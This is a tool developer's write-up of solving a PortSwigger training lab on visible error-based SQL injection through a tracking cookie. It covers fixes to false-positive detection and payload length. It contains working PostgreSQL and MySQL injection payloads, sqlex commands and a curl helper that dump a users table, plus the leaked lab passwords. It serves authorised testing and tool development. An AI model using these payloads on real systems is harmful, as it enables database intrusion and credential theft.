# LAB-26 — PortSwigger Web Security Academy, visible error-based SQL injection

**Target** `https://0a9300f004b72e9b81956c23006c00e9.web-security-academy.net/`, `Cookie: TrackingId=…`
**Lab** "Visible error-based SQL injection"
**Objective** — "The application uses a tracking cookie for analytics, and performs a SQL
query containing the value of the submitted cookie. The results of the SQL query are not
returned. The database contains a different table called `users`, with columns called
`username` and `password`. To solve the lab, find a way to leak the password for the
`administrator` user, then log in to their account."
Backend: **PostgreSQL 12.22**.
**Transcript** [`../transcripts/LAB-26-portswigger-visible-error.txt`](../transcripts/LAB-26-portswigger-visible-error.txt)
**Instance** ephemeral. Two instances appear in the transcript: the first
(`0ac900ab…`) was torn down by the Academy mid-session and the lab was relaunched as
`0a9300f0…`, where the fixed build ran end to end.

[LAB-25](LAB-25.md) injected through the same kind of analytics cookie with **no** error
surface at all — one bit per request. This lab hands the errors back, which should make it
the easy one. It was not. It broke sqlex twice in the same place for two different reasons,
and then refused the fixed tool for a third reason that has nothing to do with detection
logic: **the application truncates the statement it builds at 95 characters**, and sqlex's
stock PostgreSQL error payload is about 150.

Four fixes came out of it, and the lab is the regression fixture for two of them.

## The injection point

Every response is HTML; the difference is the status code and whether the failing statement
is printed:

| Cookie | status | page |
| --- | --- | --- |
| `TrackingId=XlA8TvgX2RNUXpGP` | 200 | normal, 11517 bytes |
| `TrackingId=XlA8TvgX2RNUXpGP'` | **500** | `Unterminated string literal started at position 52 in SQL SELECT * FROM tracking WHERE id = 'XlA8TvgX2RNUXpGP''. Expected  char` |
| `TrackingId=XlA8TvgX2RNUXpGP''` | 200 | normal |

The 500 prints the query. That is the channel — and, as it turns out, also the trap.

## Bug 1 — a quoted token is not evidence

Cold run, stock build:

```
[SUCCESS] 'TrackingId' is vulnerable
  Backend  : Microsoft SQL Server
  Technique: error-based
  Payload  :  AND 3082 IN (SELECT ('r0oth3x49~1337~END'))--
```

Wrong backend, off a payload that never executed. The MSSQL string payload carries the
marker as a **literal**, and PostgreSQL's parse error quotes the offending token straight
back:

```
ERROR: syntax error at or near "r0oth3x49"
```

`checkErrorBased` had a fallback that accepted a bare `strings.Contains(evidence,
"r0oth3x49")` when no error regex matched. A parse error therefore read as a confirmed
error-based injection, and the reported DBMS was whichever DBMS the payload was written for.

**Fix** (`internal/detection/injection.go`) — the marker must arrive **delimited**,
`…~value~END`, which is the only shape that requires the server to have built the string:

```go
var markerDelimited = regexp.MustCompile(`(?is)(?:r0oth3x49|START|Injected)~.*?~END`)
```

## Bug 2 — a truncated echo is still an echo

With bug 1 fixed the tool reported *the same thing again*, one payload later. With a `'`
prefix the app no longer raises a bare parse error — it prints its own failing statement,
and the statement contains the payload, marker and all:

```
Unterminated string literal started at position 95 in SQL SELECT * FROM tracking WHERE id =
'XlA8TvgX2RNUXpGP' AND 3082 IN (SELECT ('r0oth3x49~1337~END')'. Expected  char
```

`StripPayloadEcho` exists for exactly this and did not fire, because it removes a
**verbatim** copy of the payload and this echo is **truncated** — the trailing `)--` is
missing. Not a verbatim copy, not stripped, marker survives, delimited, accepted.

**Fix** (`internal/utils/http.go`) — `StripEchoedMarkers`, which judges the marker by what
*precedes* it. In an echo the marker is preceded by the payload's own SQL; in real DBMS
output it is preceded by error prose (`varchar value '`, `type numeric: "`). Compare the ten
characters before the marker in the response against the ten before it in the payload; if
they match, blank it.

Both fixes are pinned by tests built from the actual lab response:
`internal/detection/errorbased_marker_test.go`, `internal/utils/echomarker_test.go`.

## The wall — a 95-character query

Fixed build, third run:

```
[WARNING] parameter 'TrackingId' does not appear to be injectable
[CRITICAL] no injectable parameters found
```

Correct, and useless. The target's budget, measured by padding a working payload with
spaces before its comment (the cookie value emptied first, so the payload gets the whole
budget):

```
total=60 -> ok
total=61 -> TRUNCATED
```

`SELECT * FROM tracking WHERE id = '` is 35 characters, and 35 + 60 = 95 — the position the
error message names. Anything longer is cut mid-expression, so the server answers with a
parse error instead of running the payload. sqlex's stock PostgreSQL error payload spells
the marker out as a `CHR(114)||CHR(48)||…` chain, about 150 characters. It could never fit.

That chain exists for a good reason — a payload that never contains the marker literal
cannot be echoed into a false positive, which is bug 1 solved by construction. But it costs
more room than this target has.

## Fix 3 and 4 — making the tool fit

**A compact cast vector** (`internal/payloads/payloads.json`). PostgreSQL leaks a value by
failing to cast it:

```
vector : AND 1=[INFERENCE]::INT          # 10 characters of overhead, versus ~120
detect : AND 1=(SELECT 'x'||668*2)::INT  # 1336 is computed, not sent -- echo-proof
```

plus a `cast_error` regex to read the value out of `invalid input syntax for type integer:
"…"`, and compact unqualified dump/count templates.

**`--max-payload-len N`** — payloads longer than the budget are skipped rather than sent.
On a truncating target they are guaranteed parse errors: wasted requests, and a
"not injectable" verdict that is an artifact of the tool's own payload length.

**`expandTextCoercion`** (`internal/extract/extractor.go`). `(SELECT password FROM users
LIMIT 1)::INT` fails and prints the password — that is the point. `(SELECT COUNT(*) FROM
users)::INT` **succeeds**, because a count is already a number, and a cast that succeeds
prints nothing. Behind a bare cast vector each query payload is now also offered as
`('~'||payload)`, forcing the value into text; `cast_error` drops the `~` back off. The
plain form is tried first because it is shorter, and on this target the shortest form is
often the only one that fits.

**`buildDumpPayloads`** (`internal/enumeration/advance.go`). The dump query carries
`ORDER BY username,password` so that row 3 of one column is row 3 of the other. Here that
ordered form renders at 86 characters and never fits, so the whole dump came back `NULL`.
The unordered form is now offered as a fallback *after* it — the rows arrive, and their
alignment rests on the DBMS returning a stable order rather than on the query saying so.

## The run

```sh
# 1. Detect through the cookie, fingerprint, read identity.
sqlex -u "https://…/" --cookie "TrackingId=" -t E -b --flush-session \
      --threads 8 --max-payload-len 60 --banner --current-user --current-db

# 2. Read the credential table.
sqlex -u "https://…/" --cookie "TrackingId=" -t E -b --threads 8 \
      --max-payload-len 60 -D public -T users -C 'username,password' --count --dump
```

Two hints, both read off the target rather than guessed: `--cookie "TrackingId="` empties
the tracking value so the payload gets the whole budget, and `--max-payload-len 60` is the
budget that was measured. No `--dbms`, no prefix/suffix, no `--level`.

## Result

```
[INFO] testing 'COOKIE' parameter 'TrackingId'
[SUCCESS] 'TrackingId' is vulnerable
  Backend  : PostgreSQL
  Technique: error-based
  Title    : PostgreSQL AND error-based - WHERE or HAVING clause (compact cast)
  Payload  : ' AND 1=(SELECT 'x'||668*2)::INT--
  Evidence : DBMS error message reflected the injected expression's result in the response body

[INFO] banner: 'PostgreSQL 12.22 (Ubuntu 12.22-0ubuntu0.20.04.4) on x86_64-pc-linux-gnu, compiled by gcc (Ubuntu 9.4.0-1ubuntu1~20.04.2) 9.4.0, 64-bit'
[INFO] current user: 'peter'
[INFO] current database: 'public'

[STATS] 53 requests in 79.9s
```

```
[INFO] table 'public.users' has 3 entries

[INFO] dumping table 'public.users' (3 rows)

+---------------+----------------------+
| username      | password             |
+---------------+----------------------+
| administrator | 9qm7j3feoxfjy8uppksz |
| wiener        | knhhd906mphh7yregqmv |
| carlos        | s859t64her3bu92c35xs |
+---------------+----------------------+

[STATS] 11 requests in 12.1s
```

Eleven requests for the whole table. Error-based returns a **value** per request, not a bit
— compare [LAB-25](LAB-25.md)'s 669 requests for the same three rows over a boolean oracle.

Note the banner: 120 characters, returned whole. The 95-character cap is on the **query the
app builds**, not on the error message it prints, so a short query can return a long value.

## Ground truth

A different payload shape, driven by hand — no marker, an explicit `||'x'` where a number
is expected — asking for the same facts:

```sh
B="https://<instance>.web-security-academy.net"
ask() { curl -sk "$B/" -H "Cookie: TrackingId=' AND 1=(SELECT $1)::INT--" | grep -oE 'type integer: "[^"]*"'; }

ask "username FROM users LIMIT 1"    # type integer: "administrator"
ask "password FROM users LIMIT 1"    # type integer: "9qm7j3feoxfjy8uppksz"
ask "COUNT(*)||'x' FROM users"       # type integer: "3x"
```

Then the lab's own check — log in with what was leaked:

```
POST /login   username=administrator&password=9qm7j3feoxfjy8uppksz
HTTP/2 302 ; location: /my-account?id=administrator

GET /my-account?id=administrator   ->  Your username is: administrator
GET /                              ->  widgetcontainer-lab-status is-solved
```

**Solved.**

## No regression on the labs that already worked

The stricter marker rule could in principle have cost detections elsewhere, so the two
local error-based labs were re-run on the fixed build:

```
# LAB-11, PostgreSQL 16.14 — now detected through the new compact vector
[SUCCESS] 'id' is vulnerable
  Backend  : PostgreSQL
  Title    : PostgreSQL AND error-based - WHERE or HAVING clause (compact cast)
  Payload  :  AND 1=(SELECT 'x'||668*2)::INT--
[STATS] 331 requests in 3.2s
+---------------+--------------+
| administrator | pg_adm1n_k3y |
| carlos        | montoya      |
| wiener        | peter        |
+---------------+--------------+

# LAB-13, sqli-labs Less-1, MySQL 5.5.44 — unchanged, still the BIGINT marker payload
[SUCCESS] 'id' is vulnerable
  Backend  : MySQL
  Title    : MySQL >= 5.5 AND error-based - WHERE, HAVING, ORDER BY or GROUP BY clause (BIGINT UNSIGNED)
  Payload  : ' AND (SELECT(!x-~0)FROM(SELECT CONCAT_WS(0x28,0x496e6a65637465647e,0x72306f746833783439,0x7e454e44)x)y)-- wXyW
[STATS] 13 requests in 0.4s
```

The PostgreSQL rows match `labs/seed-postgres.sql` exactly. MySQL still detects through the
delimited-marker path, which is the path the new rule tightens — the marker arrives inside
`Injected~…~END`, as it always did.

## What this lab is worth keeping for

- Two false positives with the same symptom and different causes. The first is a payload
  fragment quoted back by the parser; the second is the whole payload echoed by the
  application, truncated just enough to slip past a verbatim strip. Both reported
  `Microsoft SQL Server, confirmed` against PostgreSQL — a wrong answer stated confidently,
  which is worse than no answer.
- A target constraint that no amount of detection logic solves: if the payload does not fit,
  nothing downstream matters. `--max-payload-len` turns that from a silent "not injectable"
  into a measurable budget the tool works within.
- Visible errors are not a lesser channel than UNION. One request, one value, no inference.
